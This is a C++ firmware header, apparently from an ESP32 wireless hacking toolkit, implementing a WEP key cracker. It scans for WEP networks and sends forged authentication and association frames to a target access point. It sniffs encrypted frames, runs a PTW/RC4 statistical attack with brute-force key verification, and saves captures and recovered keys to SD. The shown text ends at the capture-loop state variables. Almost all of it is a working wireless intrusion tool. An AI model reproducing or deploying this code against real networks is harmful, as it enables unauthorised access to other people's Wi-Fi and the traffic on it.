#pragma once
// WEP Cracker - FAITHFUL port of V1 src/wep_crack.h, pixel-exact + complete.
// The PTW/RC4 crack core (Bloom dedup, Klein votes via ptwAddN, key-ranking,
// single-sample ICV/CRC32 verify, deep-crack phases) is kept byte-for-byte from
// V1. The UI is redrawn through the Display facade at the SAME coordinates,
// colours (WC_* RGB565), font sizes and layout as V1; SD (.cap + key file) goes
// through the Storage service; input uses ctx.nav + ctx.key (ENTER replay,
// 'c' deep crack, 'r' reset, BACK quit - the exact V1 keys, now that Context
// exposes ctx.key). The V1 blocking scan/pick/capture flow is refactored into a
// Module state machine so the Kernel keeps ownership of the lifecycle; the
// deep-crack and fake-auth steps stay intentionally blocking as in V1.
//
// Flow: enter() allocs engine buffers + scans WEP APs -> PICK list ->
// fake-auth (best effort) -> live capture + ARP replay + milestone auto-crack ->
// KEY FOUND card. Full teardown (promiscuous off, buffers freed) in exit().
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <cstring>
#include <cstdio>
#include <cstdarg>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/wifi_raw.h"   // ieee80211_raw_frame_sanity_check (shared)
#include "../../core/theme.h"
#include "../../core/layout.h"
#include "../../core/wifi_bands.h" // dual-band support (ensureDualBand, no-op off EVIL_DUALBAND)

namespace evil {

// ===========================================================================
//  Engine + UI state (uniquely namespaced; module is a singleton, mirrors the
//  V1 file-scope globals). UI draws through g_disp, exactly like V1 used the
//  global M5.Display.
// ===========================================================================
namespace wepcrack {

struct Target { uint8_t bssid[6]; char ssid[33]; uint8_t ch; int8_t rssi; };

static Display* g_disp = nullptr;

// ---- capture ring (filled by the promiscuous callback) --------------------
#define WEP_CAPQ   32
#define WEP_FRMAX  256
struct Frame { uint16_t len; uint8_t data[WEP_FRMAX]; };
static Frame*            g_q     = nullptr;
static volatile uint16_t g_qHead = 0, g_qTail = 0;

static uint8_t           g_bssid[6];
static volatile uint32_t g_rxData = 0;
static volatile uint32_t g_rxWep  = 0;

// dedup IV : Bloom 32 KB (262144 bits), k=4
#define WEP_BLOOM_BYTES 32768u
#define WEP_BLOOM_BITS  262144u
#define WEP_BLOOM_HALF  16384u   // #113: split into two 16K blocks (see g_bloom/g_bloom2)
// #113 OOM fix: the full 262144-bit filter was ONE 32K calloc. With WiFi resident
// at boot the largest free block collapses to ~30K (see enter() note), so that
// single 32K request OOM'd every launch even with ~95K total free. Splitting the
// SAME filter across two 16K blocks keeps all 262144 bits (zero correctness
// change: k=4, same math) but only ever needs a 16K contiguous hole.
static uint8_t*          g_bloom  = nullptr;   // bytes [0 .. 16383]
static uint8_t*          g_bloom2 = nullptr;   // bytes [16384 .. 32767]
static inline uint8_t&   bloomByte(uint32_t idx) {
  return (idx < WEP_BLOOM_HALF) ? g_bloom[idx] : g_bloom2[idx - WEP_BLOOM_HALF];
}
static uint32_t          g_uniqIv = 0, g_totIv = 0;
static uint32_t          g_arpVotes = 0;

// g_arp / g_cand / g_targets are heap-allocated in enter() and freed in exit()
// (were ~1.9K of permanent .bss). Only the main task touches them.
static uint8_t*          g_arp = nullptr;          // [WEP_FRMAX]
static uint16_t          g_arpLen = 0;
static bool              g_haveArp = false;
static uint32_t          g_replayTx = 0;

// ---- PTW ------------------------------------------------------------------
#define WEP_KL    13
#define WEP_CAND  24
#define WEP_NSAMP 24
static uint16_t* g_votes  = nullptr;      // [WEP_KL][256] saturating
static uint8_t*  g_samp   = nullptr;      // [WEP_NSAMP][80]
static uint8_t   g_sampLen[WEP_NSAMP];
static uint8_t   g_nsamp  = 0;
static uint8_t (*g_cand)[WEP_CAND] = nullptr;  // [WEP_KL][WEP_CAND], heap (see g_arp)
static int       g_sbest[WEP_KL];
static uint32_t  g_sgap[WEP_KL];
static uint8_t   g_sig[WEP_KL];
static uint32_t  g_verifies = 0;
static bool      g_cracked = false;
static uint8_t   g_key[WEP_KL];
static int       g_keyLen  = 0;
// deep-crack progress
static bool        g_dcActive = false;
static const char* g_dcPhase  = "";
static int         g_dcLen    = 0;
static uint32_t    g_dcMax    = 1;
static void        dcDraw();

static const uint8_t ARP_KNOWN[15] = { 0xAA,0xAA,0x03,0x00,0x00,0x00,0x08,0x06,
                                       0x00,0x01,0x08,0x00,0x06,0x04,0x00 };

static inline bool macEq(const uint8_t* a, const uint8_t* b) {
  for (int i = 0; i < 6; i++) if (a[i] != b[i]) return false; return true;
}
static inline bool isBcast(const uint8_t* a) {
  for (int i = 0; i < 6; i++) if (a[i] != 0xFF) return false; return true;
}
static bool bloomSeenAdd(uint32_t iv) {
  uint32_t a = iv * 2654435761u, b = (iv ^ 0x9E3779B9u) * 40503u | 1u;
  bool seen = true;
  for (int i = 0; i < 4; i++) {
    uint32_t p = (a + (uint32_t)i * b) & (WEP_BLOOM_BITS - 1), idx = p >> 3; uint8_t m = (uint8_t)(1u << (p & 7));
    uint8_t& bb = bloomByte(idx);
    if (!(bb & m)) { seen = false; bb |= m; }
  }
  return seen;
}
static const uint8_t SNAP6[6] = { 0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00 };
static uint32_t g_dataVotes = 0;
static inline int hdrLen(const uint8_t* p) { return (p[0] & 0x80) ? 26 : 24; }

// ---- CRC32 (IEEE 802.3 = WEP ICV) -----------------------------------------
// Constant reflected table (poly 0xEDB88320), kept in flash instead of 1K of .bss.
static const uint32_t g_crcTab[256] = {
  0x00000000u, 0x77073096u, 0xEE0E612Cu, 0x990951BAu, 0x076DC419u, 0x706AF48Fu,
  0xE963A535u, 0x9E6495A3u, 0x0EDB8832u, 0x79DCB8A4u, 0xE0D5E91Eu, 0x97D2D988u,
  0x09B64C2Bu, 0x7EB17CBDu, 0xE7B82D07u, 0x90BF1D91u, 0x1DB71064u, 0x6AB020F2u,
  0xF3B97148u, 0x84BE41DEu, 0x1ADAD47Du, 0x6DDDE4EBu, 0xF4D4B551u, 0x83D385C7u,
  0x136C9856u, 0x646BA8C0u, 0xFD62F97Au, 0x8A65C9ECu, 0x14015C4Fu, 0x63066CD9u,
  0xFA0F3D63u, 0x8D080DF5u, 0x3B6E20C8u, 0x4C69105Eu, 0xD56041E4u, 0xA2677172u,
  0x3C03E4D1u, 0x4B04D447u, 0xD20D85FDu, 0xA50AB56Bu, 0x35B5A8FAu, 0x42B2986Cu,
  0xDBBBC9D6u, 0xACBCF940u, 0x32D86CE3u, 0x45DF5C75u, 0xDCD60DCFu, 0xABD13D59u,
  0x26D930ACu, 0x51DE003Au, 0xC8D75180u, 0xBFD06116u, 0x21B4F4B5u, 0x56B3C423u,
  0xCFBA9599u, 0xB8BDA50Fu, 0x2802B89Eu, 0x5F058808u, 0xC60CD9B2u, 0xB10BE924u,
  0x2F6F7C87u, 0x58684C11u, 0xC1611DABu, 0xB6662D3Du, 0x76DC4190u, 0x01DB7106u,
  0x98D220BCu, 0xEFD5102Au, 0x71B18589u, 0x06B6B51Fu, 0x9FBFE4A5u, 0xE8B8D433u,
  0x7807C9A2u, 0x0F00F934u, 0x9609A88Eu, 0xE10E9818u, 0x7F6A0DBBu, 0x086D3D2Du,
  0x91646C97u, 0xE6635C01u, 0x6B6B51F4u, 0x1C6C6162u, 0x856530D8u, 0xF262004Eu,
  0x6C0695EDu, 0x1B01A57Bu, 0x8208F4C1u, 0xF50FC457u, 0x65B0D9C6u, 0x12B7E950u,
  0x8BBEB8EAu, 0xFCB9887Cu, 0x62DD1DDFu, 0x15DA2D49u, 0x8CD37CF3u, 0xFBD44C65u,
  0x4DB26158u, 0x3AB551CEu, 0xA3BC0074u, 0xD4BB30E2u, 0x4ADFA541u, 0x3DD895D7u,
  0xA4D1C46Du, 0xD3D6F4FBu, 0x4369E96Au, 0x346ED9FCu, 0xAD678846u, 0xDA60B8D0u,
  0x44042D73u, 0x33031DE5u, 0xAA0A4C5Fu, 0xDD0D7CC9u, 0x5005713Cu, 0x270241AAu,
  0xBE0B1010u, 0xC90C2086u, 0x5768B525u, 0x206F85B3u, 0xB966D409u, 0xCE61E49Fu,
  0x5EDEF90Eu, 0x29D9C998u, 0xB0D09822u, 0xC7D7A8B4u, 0x59B33D17u, 0x2EB40D81u,
  0xB7BD5C3Bu, 0xC0BA6CADu, 0xEDB88320u, 0x9ABFB3B6u, 0x03B6E20Cu, 0x74B1D29Au,
  0xEAD54739u, 0x9DD277AFu, 0x04DB2615u, 0x73DC1683u, 0xE3630B12u, 0x94643B84u,
  0x0D6D6A3Eu, 0x7A6A5AA8u, 0xE40ECF0Bu, 0x9309FF9Du, 0x0A00AE27u, 0x7D079EB1u,
  0xF00F9344u, 0x8708A3D2u, 0x1E01F268u, 0x6906C2FEu, 0xF762575Du, 0x806567CBu,
  0x196C3671u, 0x6E6B06E7u, 0xFED41B76u, 0x89D32BE0u, 0x10DA7A5Au, 0x67DD4ACCu,
  0xF9B9DF6Fu, 0x8EBEEFF9u, 0x17B7BE43u, 0x60B08ED5u, 0xD6D6A3E8u, 0xA1D1937Eu,
  0x38D8C2C4u, 0x4FDFF252u, 0xD1BB67F1u, 0xA6BC5767u, 0x3FB506DDu, 0x48B2364Bu,
  0xD80D2BDAu, 0xAF0A1B4Cu, 0x36034AF6u, 0x41047A60u, 0xDF60EFC3u, 0xA867DF55u,
  0x316E8EEFu, 0x4669BE79u, 0xCB61B38Cu, 0xBC66831Au, 0x256FD2A0u, 0x5268E236u,
  0xCC0C7795u, 0xBB0B4703u, 0x220216B9u, 0x5505262Fu, 0xC5BA3BBEu, 0xB2BD0B28u,
  0x2BB45A92u, 0x5CB36A04u, 0xC2D7FFA7u, 0xB5D0CF31u, 0x2CD99E8Bu, 0x5BDEAE1Du,
  0x9B64C2B0u, 0xEC63F226u, 0x756AA39Cu, 0x026D930Au, 0x9C0906A9u, 0xEB0E363Fu,
  0x72076785u, 0x05005713u, 0x95BF4A82u, 0xE2B87A14u, 0x7BB12BAEu, 0x0CB61B38u,
  0x92D28E9Bu, 0xE5D5BE0Du, 0x7CDCEFB7u, 0x0BDBDF21u, 0x86D3D2D4u, 0xF1D4E242u,
  0x68DDB3F8u, 0x1FDA836Eu, 0x81BE16CDu, 0xF6B9265Bu, 0x6FB077E1u, 0x18B74777u,
  0x88085AE6u, 0xFF0F6A70u, 0x66063BCAu, 0x11010B5Cu, 0x8F659EFFu, 0xF862AE69u,
  0x616BFFD3u, 0x166CCF45u, 0xA00AE278u, 0xD70DD2EEu, 0x4E048354u, 0x3903B3C2u,
  0xA7672661u, 0xD06016F7u, 0x4969474Du, 0x3E6E77DBu, 0xAED16A4Au, 0xD9D65ADCu,
  0x40DF0B66u, 0x37D83BF0u, 0xA9BCAE53u, 0xDEBB9EC5u, 0x47B2CF7Fu, 0x30B5FFE9u,
  0xBDBDF21Cu, 0xCABAC28Au, 0x53B39330u, 0x24B4A3A6u, 0xBAD03605u, 0xCDD70693u,
  0x54DE5729u, 0x23D967BFu, 0xB3667A2Eu, 0xC4614AB8u, 0x5D681B02u, 0x2A6F2B94u,
  0xB40BBE37u, 0xC30C8EA1u, 0x5A05DF1Bu, 0x2D02EF8Du,
};
static uint32_t crc32b(const uint8_t* d, int len) {
  uint32_t c = 0xFFFFFFFFu;
  for (int i = 0; i < len; i++) c = g_crcTab[(c ^ d[i]) & 0xFF] ^ (c >> 8);
  return c ^ 0xFFFFFFFFu;
}
// ---- RC4 ------------------------------------------------------------------
static void rc4ksa(const uint8_t* key, int klen, uint8_t S[256]) {
  for (int i = 0; i < 256; i++) S[i] = (uint8_t)i;
  int j = 0, ki = 0;
  for (int i = 0; i < 256; i++) { j = (j + S[i] + key[ki]) & 255;
    uint8_t t = S[i]; S[i] = S[j]; S[j] = t; if (++ki == klen) ki = 0; }
}
static void ptwAddN(const uint8_t iv[3], const uint8_t* ks, int nmax) {
  uint8_t S[256]; for (int i = 0; i < 256; i++) S[i] = (uint8_t)i;
  int j = 0; for (int i = 0; i < 3; i++) { j = (j + S[i] + iv[i]) & 255;
    uint8_t t = S[i]; S[i] = S[j]; S[j] = t; }
  uint8_t Sinv[256]; for (int i = 0; i < 256; i++) Sinv[S[i]] = (uint8_t)i;
  uint32_t cumS = 0;
  for (int n = 0; n < nmax; n++) {
    int i = n + 3;
    cumS += S[i];
    int z = ks[i - 1];
    int sigma = (Sinv[(i - z) & 255] - (int)(j + cumS)) & 255;
    uint16_t* v = &g_votes[n * 256 + sigma];
    if (*v < 0xFFFF) (*v)++;
  }
}
static inline void sigma2key(const uint8_t* sig, int kl, uint8_t* key) {
  int prev = 0; for (int n = 0; n < kl; n++) { key[n] = (uint8_t)((sig[n] - prev) & 255); prev = sig[n]; }
}
static bool wepVerify(const uint8_t* key, int kl) {
  if (g_nsamp == 0) return false;
  const uint8_t* sm = &g_samp[0];
  const uint8_t* iv = sm; const uint8_t* ct = sm + 4;
  int clen = (int)g_sampLen[0] - 4;
  if (clen < 8 || clen > 76) return false;
  uint8_t rk[16]; rk[0] = iv[0]; rk[1] = iv[1]; rk[2] = iv[2]; memcpy(rk + 3, key, kl);
  uint8_t S[256]; rc4ksa(rk, 3 + kl, S);
  int a = 0, b = 0; uint8_t pt[80];
  for (int n = 0; n < 3; n++) { a = (a + 1) & 255; b = (b + S[a]) & 255;
    uint8_t t = S[a]; S[a] = S[b]; S[b] = t; pt[n] = ct[n] ^ S[(S[a] + S[b]) & 255]; }
  if (pt[0] != 0xAA || pt[1] != 0xAA || pt[2] != 0x03) return false;
  for (int n = 3; n < clen; n++) { a = (a + 1) & 255; b = (b + S[a]) & 255;
    uint8_t t = S[a]; S[a] = S[b]; S[b] = t; pt[n] = ct[n] ^ S[(S[a] + S[b]) & 255]; }
  uint32_t crc = crc32b(pt, clen - 4);
  uint32_t icv = pt[clen - 4] | pt[clen - 3] << 8 | pt[clen - 2] << 16 | ((uint32_t)pt[clen - 1] << 24);
  return crc == icv;
}
static void buildCands(int kl) {
  for (int n = 0; n < kl; n++) {
    uint8_t taken[256]; memset(taken, 0, 256);
    for (int c = 0; c < WEP_CAND; c++) {
      int best = -1; uint32_t bv = 0;
      for (int s = 0; s < 256; s++) if (!taken[s] && g_votes[n * 256 + s] >= bv) { bv = g_votes[n * 256 + s]; best = s; }
      if (best < 0) best = 0; taken[best] = 1; g_cand[n][c] = (uint8_t)best;
    }
  }
}
static bool bruteFull(int idx, int m, const int* list, int kl, uint32_t maxVer, uint8_t out[WEP_KL]) {
  if (idx == m) {
    uint8_t key[WEP_KL]; sigma2key(g_sig, kl, key); g_verifies++;
    if ((g_verifies & 0x1FFF) == 0) {
      delay(1);
      if (g_dcActive && (g_verifies & 0x7FFF) == 0) dcDraw();
    }
    if (wepVerify(key, kl)) { memcpy(out, key, kl); return true; }
    return false;
  }
  for (int v = 0; v < 256; v++) {
    g_sig[list[idx]] = (uint8_t)v;
    if (bruteFull(idx + 1, m, list, kl, maxVer, out)) return true;
    if (g_verifies >= maxVer) return false;
  }
  return false;
}
static bool ptwCrackLen(int kl, bool deep, uint8_t out[WEP_KL]) {
  if (g_nsamp == 0) return false;
  buildCands(kl);
  for (int n = 0; n < kl; n++) {
    uint32_t v0 = g_votes[n * 256 + g_cand[n][0]], v1 = g_votes[n * 256 + g_cand[n][1]];
    g_sbest[n] = g_cand[n][0]; g_sgap[n] = v0 - v1;
  }
  int order[WEP_KL]; for (int n = 0; n < kl; n++) order[n] = n;
  for (int a = 0; a < kl; a++) for (int b = a + 1; b < kl; b++)
    if (g_sgap[order[b]] < g_sgap[order[a]]) { int t = order[a]; order[a] = order[b]; order[b] = t; }
  g_verifies = 0; const uint32_t MAXV = deep ? 7000000u : 20000u;
  g_dcLen = kl; g_dcMax = MAXV;
  int one[1];
  g_dcPhase = "best guess";
  for (int n = 0; n < kl; n++) g_sig[n] = g_sbest[n];
  if (bruteFull(0, 0, one, kl, MAXV, out)) return true;
  g_dcPhase = "single-byte sweep";
  for (int n = 0; n < kl; n++) { for (int k = 0; k < kl; k++) g_sig[k] = g_sbest[k]; one[0] = n;
    if (bruteFull(0, 1, one, kl, MAXV, out)) return true; }
  if (!deep) return false;
  g_dcPhase = "pairs (top cand)";
  for (int i = 0; i < kl; i++) for (int j = i + 1; j < kl; j++) {
    for (int k = 0; k < kl; k++) g_sig[k] = g_sbest[k];
    for (int ci = 0; ci < WEP_CAND; ci++) { g_sig[i] = g_cand[i][ci];
      for (int cj = 0; cj < WEP_CAND; cj++) { g_sig[j] = g_cand[j][cj];
        uint8_t key[WEP_KL]; sigma2key(g_sig, kl, key); g_verifies++;
        if ((g_verifies & 0x1FFF) == 0) { delay(1); if (g_dcActive && (g_verifies & 0x7FFF) == 0) dcDraw(); }
        if (wepVerify(key, kl)) { memcpy(out, key, kl); return true; }
      }
    }
    if (g_verifies >= MAXV) return false;
  }
  g_dcPhase = "pairs (full, weak)";
  int T = kl < 7 ? kl : 7; int pair[2];
  for (int i = 0; i < T; i++) for (int j = i + 1; j < T; j++) {
    for (int k = 0; k < kl; k++) g_sig[k] = g_sbest[k];
    pair[0] = order[i]; pair[1] = order[j];
    if (bruteFull(0, 2, pair, kl, MAXV, out)) return true;
    if (g_verifies >= MAXV) return false;
  }
  return false;
}
static bool ptwCrack(bool deep) {
  uint8_t out[WEP_KL];
  g_dcActive = deep;
  bool ok = false;
  if (ptwCrackLen(5, deep, out)) { memcpy(g_key, out, 5); g_keyLen = 5; g_cracked = true; ok = true; }
  else if (ptwCrackLen(13, deep, out)) { memcpy(g_key, out, 13); g_keyLen = 13; g_cracked = true; ok = true; }
  g_dcActive = false;
  return ok;
}
static void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t* pk = (const wifi_promiscuous_pkt_t*)buf;
  const uint8_t* p = pk->payload; int len = pk->rx_ctrl.sig_len;
  if (len < 28) return;
  if ((p[0] & 0x0C) != 0x08) return;
  if (!(p[1] & 0x40)) return;
  uint8_t tods = p[1] & 0x01, fromds = (p[1] & 0x02) >> 1;
  const uint8_t* a1 = p + 4; const uint8_t* a2 = p + 10; const uint8_t* a3 = p + 16;
  const uint8_t* bss;
  if (!tods && !fromds) bss = a3;
  else if (tods && !fromds) bss = a1;
  else if (!tods && fromds) bss = a2;
  else return;
  if (!macEq(bss, (uint8_t*)g_bssid)) return;
  int hl = hdrLen(p);
  if (len < hl + 4) return;
  if (p[hl + 3] & 0x20) return;
  uint16_t nx = (uint16_t)((g_qHead + 1) % WEP_CAPQ);
  if (nx == g_qTail) return;
  int cp = len > WEP_FRMAX ? WEP_FRMAX : len;
  memcpy(g_q[g_qHead].data, p, cp); g_q[g_qHead].len = (uint16_t)cp;
  g_qHead = nx;
}

// ---- SD (.cap aircrack-ng + key file) via Storage -------------------------
static fs::File g_cap;
static void capOpen(const Target& t) {
  (void)t;
  char fn[40]; int n = 0;
  do { snprintf(fn, sizeof fn, "/evil/wep/wep-%d.cap", n++); } while (storage().exists(fn));
  g_cap = storage().open(fn, "w", true);
  if (!g_cap) return;
  const uint8_t gh[24] = { 0xd4,0xc3,0xb2,0xa1, 0x02,0x00,0x04,0x00,
                           0,0,0,0, 0,0,0,0, 0xff,0xff,0,0, 0x69,0,0,0 };
  g_cap.write(gh, 24); g_cap.flush();
  Serial.printf("[WEP] cap -> %s\n", fn);
}
static void capFrame(const uint8_t* d, uint16_t len) {
  if (!g_cap) return;
  uint32_t ts = millis(), sec = ts / 1000, usec = (ts % 1000) * 1000, L = len;
  g_cap.write((uint8_t*)&sec, 4); g_cap.write((uint8_t*)&usec, 4);
  g_cap.write((uint8_t*)&L, 4);   g_cap.write((uint8_t*)&L, 4);
  g_cap.write(d, len);
}
static void saveKey(const Target& t) {
  fs::File f = storage().open("/evil/wep/wep-keys.txt", "a", true);
  if (!f) return;
  f.printf("%s %02X:%02X:%02X:%02X:%02X:%02X ch%d  KEY ",
           t.ssid[0] ? t.ssid : "(hidden)",
           t.bssid[0], t.bssid[1], t.bssid[2], t.bssid[3], t.bssid[4], t.bssid[5], t.ch);
  for (int i = 0; i < g_keyLen; i++) f.printf("%02X%s", g_key[i], i + 1 < g_keyLen ? ":" : "");
  f.print("  ascii ");
  for (int i = 0; i < g_keyLen; i++) f.printf("%c", (g_key[i] >= 32 && g_key[i] < 127) ? g_key[i] : '.');
  f.printf("  (%d bits, %lu IV)\n", g_keyLen == 13 ? 104 : 40, (unsigned long)g_uniqIv);
  f.close();
}

// ---- UI (same coords/colours/sizes as V1, through the Display facade) ------
#define WC_BG    theme().menuBg   // general background role -> theme
#define WC_ACC   0x07FF
#define WC_OK    0x07E0
#define WC_WARN  0xFFE0
#define WC_BAD   0xF922
#define WC_GREY  0x8C71
#define WC_WHITE 0xFFFF
#define WC_HEAD  0x033F
static uint8_t g_spin = 0;
static inline char spinChar() { static const char sp[] = "|/-\\"; return sp[(g_spin) & 3]; }
static int wcW() { return g_disp->width(); }

static void pr(int x, int y, uint16_t fg, uint16_t bg, float sz, const char* fmt, ...) {
  char b[80]; va_list ap; va_start(ap, fmt); vsnprintf(b, sizeof b, fmt, ap); va_end(ap);
  g_disp->setText(fg, bg, sz); g_disp->text(x, y, b);
}
static void uiHeader(const char* title, const char* right = nullptr) {
  Display& d = *g_disp; int W = wcW();
  d.fillRect(0, 0, W, lay::px(d, 18), WC_HEAD);
  d.setText(WC_WHITE, WC_HEAD, lay::title(d)); d.text(lay::px(d, 5), lay::px(d, 3), title);
  if (right) { int tw = d.textWidth(right); d.setText(WC_WHITE, WC_HEAD, lay::title(d)); d.text(W - tw - lay::px(d, 5), lay::px(d, 3), right); }
}
static void uiFooter(const char* txt) {
  Display& d = *g_disp; int W = wcW(), H = d.height();
  d.fillRect(0, H - lay::px(d, 15), W, lay::px(d, 15), WC_HEAD);
  d.setText(WC_WHITE, WC_HEAD, lay::body(d)); d.text(lay::px(d, 5), H - lay::px(d, 12), txt);
}
static void uiBar(int x, int y, int w, int h, float frac, uint16_t col) {
  Display& d = *g_disp; if (frac < 0) frac = 0; if (frac > 1) frac = 1;
  d.drawRoundRect(x, y, w, h, lay::px(d, 2), WC_GREY);
  int fw = (int)((w - lay::px(d, 4)) * frac);
  if (fw > 0) d.fillRoundRect(x + lay::px(d, 2), y + lay::px(d, 2), fw, h - lay::px(d, 4), lay::px(d, 1), col);
}
static void uiLabel(int x, int y, uint16_t col, const char* fmt, ...) {
  char b[64]; va_list ap; va_start(ap, fmt); vsnprintf(b, sizeof b, fmt, ap); va_end(ap);
  g_disp->setText(col, WC_BG, lay::title(*g_disp)); g_disp->text(x, y, b);
}
static void uiChip(int x, int y, const char* txt, uint16_t col) {
  Display& d = *g_disp; d.setText(col, WC_BG, lay::body(d)); int tw = d.textWidth(txt);
  d.drawRoundRect(x, y, tw + lay::px(d, 8), lay::px(d, 12), lay::px(d, 3), col); d.setText(col, WC_BG, lay::body(d)); d.text(x + lay::px(d, 4), y + lay::px(d, 2), txt);
}
static void banner(const char* l1, const char* l2 = nullptr) {
  Display& d = *g_disp; d.clear(WC_BG);
  uiHeader("WEP CRACKER");
  d.setText(WC_ACC, WC_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 44), l1);
  if (l2) { d.setText(WC_WHITE, WC_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 70), l2); }
  // #113: these screens are drawn and then a BLOCKING op runs (scan, deep crack,
  // exit hold) before the kernel loop would present(). With auto-buffer armed the
  // frame lives in the off-screen canvas, so blit it now or it never shows. V1's
  // M5.Display drew immediately; flush() here restores that visible-during-block
  // behaviour (the "scan en cours" / fake-auth / deep-crack screens were invisible).
  d.flush();
}
static void stageScreen(const char* step, const char* detail, uint16_t col = WC_ACC) {
  Display& d = *g_disp; d.clear(WC_BG);
  uiHeader("WEP CRACKER");
  char s[48]; snprintf(s, sizeof s, "%c %s", spinChar(), step);
  d.setText(col, WC_BG, lay::big(d)); d.text(lay::px(d, 8), lay::px(d, 46), s);
  if (detail) { d.setText(WC_GREY, WC_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 78), detail); }
  g_spin++;
  d.flush();   // #113: shown during the blocking WiFi scan / fake-auth (see banner())
}
static void dcDraw() {
  Display& d = *g_disp; d.clear(WC_BG);
  uiHeader("DEEP CRACK", g_dcLen == 13 ? "104 bits" : "40 bits");
  uiLabel(lay::px(d, 8), lay::px(d, 26), WC_ACC, "%c %s", spinChar(), g_dcPhase);
  uiLabel(lay::px(d, 8), lay::px(d, 50), WC_WHITE, "verifs: %lu", (unsigned long)g_verifies);
  float fr = (float)g_verifies / (float)(g_dcMax ? g_dcMax : 1);
  uiBar(lay::px(d, 8), lay::px(d, 74), wcW() - lay::px(d, 16), lay::px(d, 16), fr, WC_WARN);
  uiFooter("PTW crack running - please wait");
  g_spin++;
  d.flush();   // #113: deep crack runs blocking in bruteFull(); present progress now
}
static int rssiBars(int8_t r) { if (r >= -45) return 4; if (r >= -60) return 3; if (r >= -72) return 2; if (r >= -85) return 1; return 0; }
static void drawBars(int x, int y, int bars) {
  Display& d = *g_disp;
  for (int i = 0; i < 4; i++) {
    int bh = lay::px(d, 3) + i * lay::px(d, 3); uint16_t c = (i < bars) ? WC_OK : WC_GREY;
    d.fillRect(x + i * lay::px(d, 5), y + lay::px(d, 12) - bh, lay::px(d, 4), bh, c);
  }
}

// ---- scan + fake-auth (both best effort, blocking like V1) ----------------
static Target* g_targets = nullptr;   // [32], heap (see g_arp)
static int    g_nTargets = 0;
static void scanWep() {
  g_nTargets = 0;
  stageScreen("WiFi scan", "searching WEP networks...");
  WiFi.mode(WIFI_STA); WiFi.disconnect();
  bands::ensureDualBand();   // dual-band scan so a 5GHz WEP AP would appear (no-op elsewhere)
  int n = WiFi.scanNetworks(false, true);
  for (int i = 0; i < n && g_nTargets < 32; i++) {
    if (WiFi.encryptionType(i) != WIFI_AUTH_WEP) continue;
    Target& t = g_targets[g_nTargets]; memset(&t, 0, sizeof t);
    const uint8_t* b = WiFi.BSSID(i); if (b) memcpy(t.bssid, b, 6);
    strncpy(t.ssid, WiFi.SSID(i).c_str(), 32);
    t.ch = (uint8_t)WiFi.channel(i); t.rssi = (int8_t)WiFi.RSSI(i);
    g_nTargets++;
  }
  WiFi.scanDelete();
}

static volatile bool g_gotAuth = false, g_gotAssoc = false;
static uint8_t       g_mymac[6];
static void authCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t* pk = (const wifi_promiscuous_pkt_t*)buf;
  const uint8_t* p = pk->payload; int len = pk->rx_ctrl.sig_len;
  if (len < 28) return;
  uint8_t subtype = (p[0] & 0xF0);
  const uint8_t* dst = p + 4; const uint8_t* src = p + 10;
  if (!macEq(src, (uint8_t*)g_bssid)) return;
  if (!macEq(dst, (uint8_t*)g_mymac)) return;
  if (subtype == 0xB0) {
    if (len >= 30 && p[24] == 0 && p[25] == 0 && p[26] == 2 && p[28] == 0 && p[29] == 0) g_gotAuth = true;
  } else if (subtype == 0x10) {
    if (len >= 28 && p[26] == 0 && p[27] == 0) g_gotAssoc = true;
  }
}
static bool fakeAuth(const Target& t) {
  esp_wifi_get_mac(WIFI_IF_STA, g_mymac);
  esp_wifi_set_promiscuous_rx_cb(&authCb);
  wifi_promiscuous_filter_t fm; fm.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&fm);

  uint8_t au[30]; memset(au, 0, sizeof au);
  au[0] = 0xB0; au[1] = 0x00; au[2] = 0x3A; au[3] = 0x01;
  memcpy(au + 4,  t.bssid, 6); memcpy(au + 10, g_mymac, 6); memcpy(au + 16, t.bssid, 6);
  au[24] = 0; au[25] = 0; au[26] = 1; au[27] = 0; au[28] = 0; au[29] = 0;

  g_gotAuth = false;
  for (int tries = 0; tries < 8 && !g_gotAuth; tries++) {
    char d[32]; snprintf(d, sizeof d, "auth seq1  try %d/8", tries + 1);
    stageScreen("Fake-auth", d);
    esp_wifi_80211_tx(WIFI_IF_STA, au, 30, false);
    uint32_t t0 = millis(); while (millis() - t0 < 200 && !g_gotAuth) { delay(5); }
  }
  if (!g_gotAuth) { stageScreen("Fake-auth", "no response (continuing)", WC_WARN); delay(500); return false; }
  stageScreen("Fake-auth", "auth OK -> association", WC_OK); delay(250);

  uint8_t as[80]; int o = 0;
  as[o++] = 0x00; as[o++] = 0x00; as[o++] = 0x3A; as[o++] = 0x01;
  memcpy(as + o, t.bssid, 6); o += 6; memcpy(as + o, g_mymac, 6); o += 6; memcpy(as + o, t.bssid, 6); o += 6;
  as[o++] = 0x00; as[o++] = 0x00;
  as[o++] = 0x01; as[o++] = 0x00;
  as[o++] = 0x0A; as[o++] = 0x00;
  int sl = strlen(t.ssid);
  as[o++] = 0x00; as[o++] = (uint8_t)sl; memcpy(as + o, t.ssid, sl); o += sl;
  const uint8_t rates[] = { 0x82,0x84,0x8b,0x96,0x0c,0x12,0x18,0x24 };
  as[o++] = 0x01; as[o++] = 8; memcpy(as + o, rates, 8); o += 8;

  g_gotAssoc = false;
  for (int tries = 0; tries < 8 && !g_gotAssoc; tries++) {
    char d[32]; snprintf(d, sizeof d, "assoc req  try %d/8", tries + 1);
    stageScreen("Fake-auth", d);
    esp_wifi_80211_tx(WIFI_IF_STA, as, o, false);
    uint32_t t0 = millis(); while (millis() - t0 < 200 && !g_gotAssoc) { delay(5); }
  }
  stageScreen("Fake-auth", g_gotAssoc ? "associated!" : "assoc failed (continuing)",
              g_gotAssoc ? WC_OK : WC_WARN); delay(400);
  return g_gotAssoc;
}

// ---- live-capture runtime state (V1 captureLoop locals) -------------------
static bool     g_assoc = false, g_replay = false;
static uint32_t g_t0 = 0, g_lastTx = 0, g_lastDraw = 0, g_lastFlush = 0, g_nextCrackIv = 15000;
